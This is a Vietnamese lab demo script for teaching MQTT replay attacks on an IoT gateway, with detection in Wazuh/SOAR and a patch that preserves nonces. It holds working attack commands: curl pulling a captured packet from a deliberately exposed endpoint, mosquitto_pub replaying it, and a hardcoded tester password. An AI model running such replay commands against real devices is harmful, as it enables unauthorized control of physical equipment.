# Kịch bản DEMO LIVE — Kịch bản 2: Phát lại lệnh (SC-REPLAY-01, rule 110150 / 110190)

> **Ý tưởng:** một lệnh hợp lệ được **bắt lại và gửi lại** để thiết bị thực hiện lần nữa. Bài học: lệnh hợp lệ một lần không có nghĩa là hợp lệ mãi. Hệ thống phải chống phát lại bằng nonce dùng một lần và thời hạn ngắn.
>
> **Lỗ hổng nằm ở gateway, không ở thiết bị.** Ở chế độ yếu (`GATEWAY_REPLAY_GUARD=off`), gateway tạo nonce mới cho mỗi lần chuyển tiếp. Thiết bị không còn nhận ra gói phát lại và thực hiện lại. Thiết bị ESP32 vẫn giữ cơ chế chống trùng.

> Vai trò: **Operator/Host** (chạy gateway, ARM board) · **Attacker** (Kali) · **Analyst** (Defender trên dashboard).
> Thư mục làm việc: `F:\iot_new\BAN_GIAO_IOT_20261112_1920\PROJECT`.
> Hạ tầng dùng chung với kịch bản 1: broker `iot-broker.lab:8883`, Wazuh, SOAR, AI.

---

> ⚠️ **LƯU Ý SỐNG CÒN:**
> 1. **Chỉ chạy đúng 1 gateway.** Hai tiến trình trùng client‑id `physical01-gateway` sẽ đá nhau và không chuyển tiếp được lệnh. Kiểm tra trước khi bắt đầu:
>    ```powershell
>    Get-CimInstance Win32_Process -Filter "Name='python.exe'" | Where-Object { $_.CommandLine -like '*vuln_gateway*' } | Select-Object ProcessId,CommandLine
>    ```
> 2. **Phân biệt hai chế độ gateway:** `GATEWAY_REPLAY_GUARD=off` (yếu, để tấn công) và `on` (vá, để chứng minh). Chỉ đổi chế độ bằng cách dừng gateway rồi chạy lại.
> 3. **Cửa ARM 180 giây.** ARM ngay trước khi diễn phần cần lệnh. Hết cửa thì ARM lại.
> 4. **Phân tích và chặn trong 10 phút** kể từ lúc tấn công, vì SOAR chỉ chặn khi cảnh báo còn mới (≤600 giây).

---

## CHUẨN BỊ

### P0. Host — chạy GATEWAY ở chế độ YẾU (replay guard OFF)
Mở một cửa sổ PowerShell và giữ suốt buổi diễn:
```powershell
cd F:\iot_new\BAN_GIAO_IOT_20261112_1920\PROJECT
New-Item -ItemType Directory -Force evidence\local\replay | Out-Null
$env:GATEWAY_MODE='fixture'; $env:GATEWAY_REPLAY_GUARD='off'; $env:MQTT_HOST='127.0.0.1'; $env:MQTT_PORT='1884'; $env:GATEWAY_PASSWORD_FILE='infrastructure\secrets\physical01\gateway.pw'; $env:REPLAY_CAPTURE_FILE='evidence\local\replay\captured-request.json'; $env:REPLAY_EXFIL_HTTP='1'; $env:REPLAY_EXFIL_HOST='0.0.0.0'; $env:REPLAY_EXFIL_PORT='8788'; .\.venv\Scripts\python.exe -u lab-fixtures\vuln_gateway.py
```
- `GATEWAY_REPLAY_GUARD=off`: gateway tạo nonce mới cho mỗi lần chuyển tiếp, nên dễ bị phát lại.
- `REPLAY_EXFIL_HTTP=1`: mở endpoint **có chủ đích** `GET /diag/replay-capture` (chỉ trả gói đã bắt lần gần nhất). Đây là lỗ hổng lab; tắt sau buổi diễn.
- Chạy OK thì không in gì. Muốn kiểm tra: `netstat -ano | findstr :8788` phải thấy `0.0.0.0:8788 LISTENING`. Cổng `8787` để riêng cho Shuffle adapter.

### P1. Kali — CA, hosts, mật khẩu, hàm `atk`
Kali nối host qua VMnet8, dùng IP `192.168.42.1`:
```bash
sudo sed -i '/iot-broker.lab/d' /etc/hosts
echo '192.168.42.1 iot-broker.lab' | sudo tee -a /etc/hosts
# /tmp/iot_ca.crt phải có sẵn; nếu mất, tạo lại từ ca.crt
PW='-C6KxIJV0IvvBLKdzHCx-r_dxef-fQKr3U_dEhdkDiY'                # mật khẩu tester
atk() { mosquitto_pub -h iot-broker.lab -p 8883 --cafile /tmp/iot_ca.crt -i physical01-tester -u physical01-tester -P "$PW" "$@"; }
```
Lệnh `atk` dùng được khi host đã mở cổng 8883 cho mạng VMnet8 (`scripts\mqtt_8883_firewall.ps1`).

### P2. Operator — ARM board (Thonny)
1. Chọn cổng **USB Serial/CH343 (COM3)** trong Thonny.
2. Trong Thonny: `Ctrl‑D` → `Ctrl‑C` tới `>>>` → gõ:
```python
exec(open('arm_now.py').read())
```
3. Đợi thấy `PHYSICAL01 SESSION`. Sau đó **không** Ctrl‑D hay reset board, vì sẽ mất cửa ARM.
> Đòn này dùng `set_fan` là quyền hợp lệ của tester, nên **không cần leo quyền**. Chỉ cần board đã ARM và gateway ở chế độ yếu.
> Nếu board báo `ntp retry: ETIMEDOUT`, nghĩa là board không có Internet để lấy giờ. ARM vẫn được nếu giờ RTC đúng.

---

## MÀN A — Lệnh HỢP LỆ (gói sẽ bị bắt)

**Cách 1 (đúng với cử chỉ, dùng trong buổi diễn):** đưa tay **GẦN** cảm biến PAJ7620 (NEAR) để bật quạt 1.
- Board gửi sự kiện cử chỉ lên broker. Gateway chuyển thành lệnh `set_fan` bật, và **ghi gói đó vào `evidence\localeplay\captured-request.json`**. Mã `request_id` của gói là mã sự kiện của board (dạng `<boot_id>-<số thứ tự>`).
- Gateway chỉ ghi gói khi lệnh là **bật**. Đưa tay **XA** (FAR) để tắt quạt không tạo file.
- **Xảy ra:** quạt 1 (GPIO7) bật. File gói đã được ghi.
- **Nói với cô:** "Em đưa tay lại gần để bật quạt. Hệ thống ghi lại gói lệnh đó."

**Cách 2 (kiểm tra bằng lệnh, không cần cử chỉ):** từ Kali, bật quạt bằng mã yêu cầu rõ ràng:
```bash
atk -t lab/requests/physical01-tester/esp32-s3-01 -m '{"action":"set_fan","fan":1,"on":true,"request_id":"fan-R1"}'
```
Tắt quạt bằng lệnh khác:
```bash
atk -t lab/requests/physical01-tester/esp32-s3-01 -m '{"action":"set_fan","fan":1,"on":false,"request_id":"fan-off-1"}'
```
- Cách này cũng ghi gói `fan-R1` vào file, vì gateway ghi mọi yêu cầu bật quạt đi qua kênh yêu cầu.

Sau khi bật quạt, tắt quạt bằng cách đưa tay **XA** (FAR) hoặc lệnh tắt ở trên, để chuẩn bị cho Màn B.

## MÀN B — Phát lại gói cũ → quạt BẬT LẠI (đòn tấn công)
Attacker lấy gói bị bắt từ endpoint lộ lỗi (chạy trên Kali, thay `<IP-HOST>` bằng `192.168.42.1`):
```bash
curl -fsS http://192.168.42.1:8788/diag/replay-capture -o captured-request.json
cat captured-request.json
```
Attacker phát lại **đúng gói cũ**, không đổi gì:
```bash
atk -t lab/requests/physical01-tester/esp32-s3-01 -f captured-request.json
```
- **Xảy ra:** gateway (chế độ yếu) tạo nonce mới, ví dụ `fan-R1-r1`, rồi chuyển tiếp. Board thấy đây là lệnh mới và **thực hiện lại: quạt BẬT LẠI**.
- Bắn lại lần nữa → quạt lại bật.
- **Bằng chứng:** trong log gateway/broker có `replay_attempt_detected` với `forwarded_as_fresh_nonce=true` và `gateway_replay_guard=off`. Board ghi `fan_command_executed`.
- **Nói với cô:** "Cùng một gói tin cũ, không có lệnh mới, không có chữ ký mới, nhưng quạt bật lại. Vì gateway tự tạo nonce mới nên thiết bị tưởng là lệnh mới. Đây là tấn công phát lại."

> Nếu quạt không bật lại: kiểm `GATEWAY_REPLAY_GUARD=off` và gateway đang chạy (xem log broker có `physical01-gateway`).

## MÀN C — PHÒNG THỦ phát hiện trên Defender `http://127.0.0.1:8765/defender`
> Làm trong 10 phút kể từ đòn tấn công.
1. Bấm **Cập nhật**. Chọn sự cố **rule 110150** (phát lại), actor `physical01-tester`.
2. **Phần A — Phân tích sự cố:** AI nêu việc yêu cầu bị phát lại, gateway đã tạo lại nonce nên thiết bị thực hiện lại, và đề xuất vá gateway để giữ nonce gốc. AI chỉ tư vấn, không tự thực thi.
3. **Phần B — SOAR Workflow:**
   - Bước 1 Phát hiện: Wazuh đã ghi nhận cảnh báo.
   - Bước 2 Kiểm tra tài khoản: xác định `physical01-tester` và đọc quyền hiện tại.
   - Bước 3 Phê duyệt: **Xác nhận chặn** hoặc **Từ chối**. Không có nút xác nhận nếu sự cố chưa đủ điều kiện, và trang ghi lý do.
   - Bước 4 SOAR chặn: chỉ chạy sau khi được xác nhận.
   - Bước 5 Kiểm tra kết quả: đọc lại cấu hình broker. Trang luôn ghi "Chưa kiểm chứng bằng lệnh điều khiển thử".
4. (Tùy chọn) Bấm **Xác nhận chặn** để chặn tester. Sau đó có thể bấm **Khôi phục quyền tài khoản** để đưa quyền về như cũ.
- **Nói với cô:** "SOC ghi nhận đòn phát lại từ log thật. AI chỉ ra lỗ hổng nằm ở gateway và đề xuất cách vá. Người vận hành quyết định chặn."

> Trạng thái cảnh báo 110150: đã có trong `detections\wazuh\hybrid_iot_rules.xml`. Chưa kiểm chứng trên sự cố thật trong tài liệu này; nếu không thấy sự cố, xem MẸO.

## MÀN D — BẢN VÁ: giữ nonce gốc → phát lại bị từ chối
1. Cửa sổ gateway: **Ctrl‑C**. Chạy lại ở chế độ **guard ON** (giữ nonce gốc):
```powershell
$env:GATEWAY_MODE='fixture'; $env:GATEWAY_REPLAY_GUARD='on'; $env:MQTT_HOST='127.0.0.1'; $env:MQTT_PORT='1884'; $env:GATEWAY_PASSWORD_FILE='infrastructure\secrets\physical01\gateway.pw'; .\.venv\Scripts\python.exe -u lab-fixtures\vuln_gateway.py
```
2. Attacker phát lại đúng đòn cũ:
```bash
atk -t lab/requests/physical01-tester/esp32-s3-01 -m '{"action":"set_fan","fan":1,"on":true,"request_id":"fan-R1"}'
```
- **Xảy ra:** gateway giữ nguyên nonce `fan-R1`. Board đã xử lý `fan-R1` rồi nên **từ chối trùng lặp**. Quạt **không** bật lại.
- Nếu phát lại sau 15 giây, board từ chối vì hết hạn (TTL).
- **Nói với cô:** "Bản vá chỉ giữ nguyên nonce của người gọi. Thiết bị đã nhớ nonce và kiểm tra thời hạn, nên gói phát lại bị loại ngay."

---

## Ý nghĩa (tóm cho cô)
- Phát lại không cần bẻ mã hay chiếm quyền. Chỉ cần gửi lại gói cũ, rất thực tế với IoT.
- Chống phát lại phải nằm ở thiết bị (nhớ nonce + TTL). Tầng trung gian (gateway) không được tạo lại nonce của người gọi.

## MẸO KHI LỖI
- Quạt không bật lại ở Màn B → kiểm gateway đang ở `GATEWAY_REPLAY_GUARD=off` và đang chạy (chỉ một tiến trình).
- Curl ở Màn B không tải được → kiểm endpoint đang chạy: `netstat -ano | findstr :8788` trên host, và Kali nối được `192.168.42.1`.
- Board từ chối `fan_budget_exhausted` → lệnh quạt có giới hạn 8 lần mỗi phiên; ARM lại để reset.
- Board từ chối `local_arm_required` → hết cửa ARM 180 giây; ARM lại.
- Board từ chối `clock_or_expiry` → lệch giờ hoặc quá 15 giây; kiểm giờ host và giờ board.
- Không thấy sự cố 110150 trên Defender → bấm Cập nhật; nếu đã quá 10 phút thì bắn lại đòn mới.
- Board mất kết nối MQTT → soft reboot board (Ctrl‑D trong Thonny), rồi ARM lại.
- Không thấy gì trong Wazuh → kiểm collector đang ghi vào đúng volume (xem MẸO trong kịch bản 1).
- Sau buổi diễn: tắt endpoint `REPLAY_EXFIL` (dừng gateway), xóa `evidence\local\replay\captured-request.json` nếu không cần.
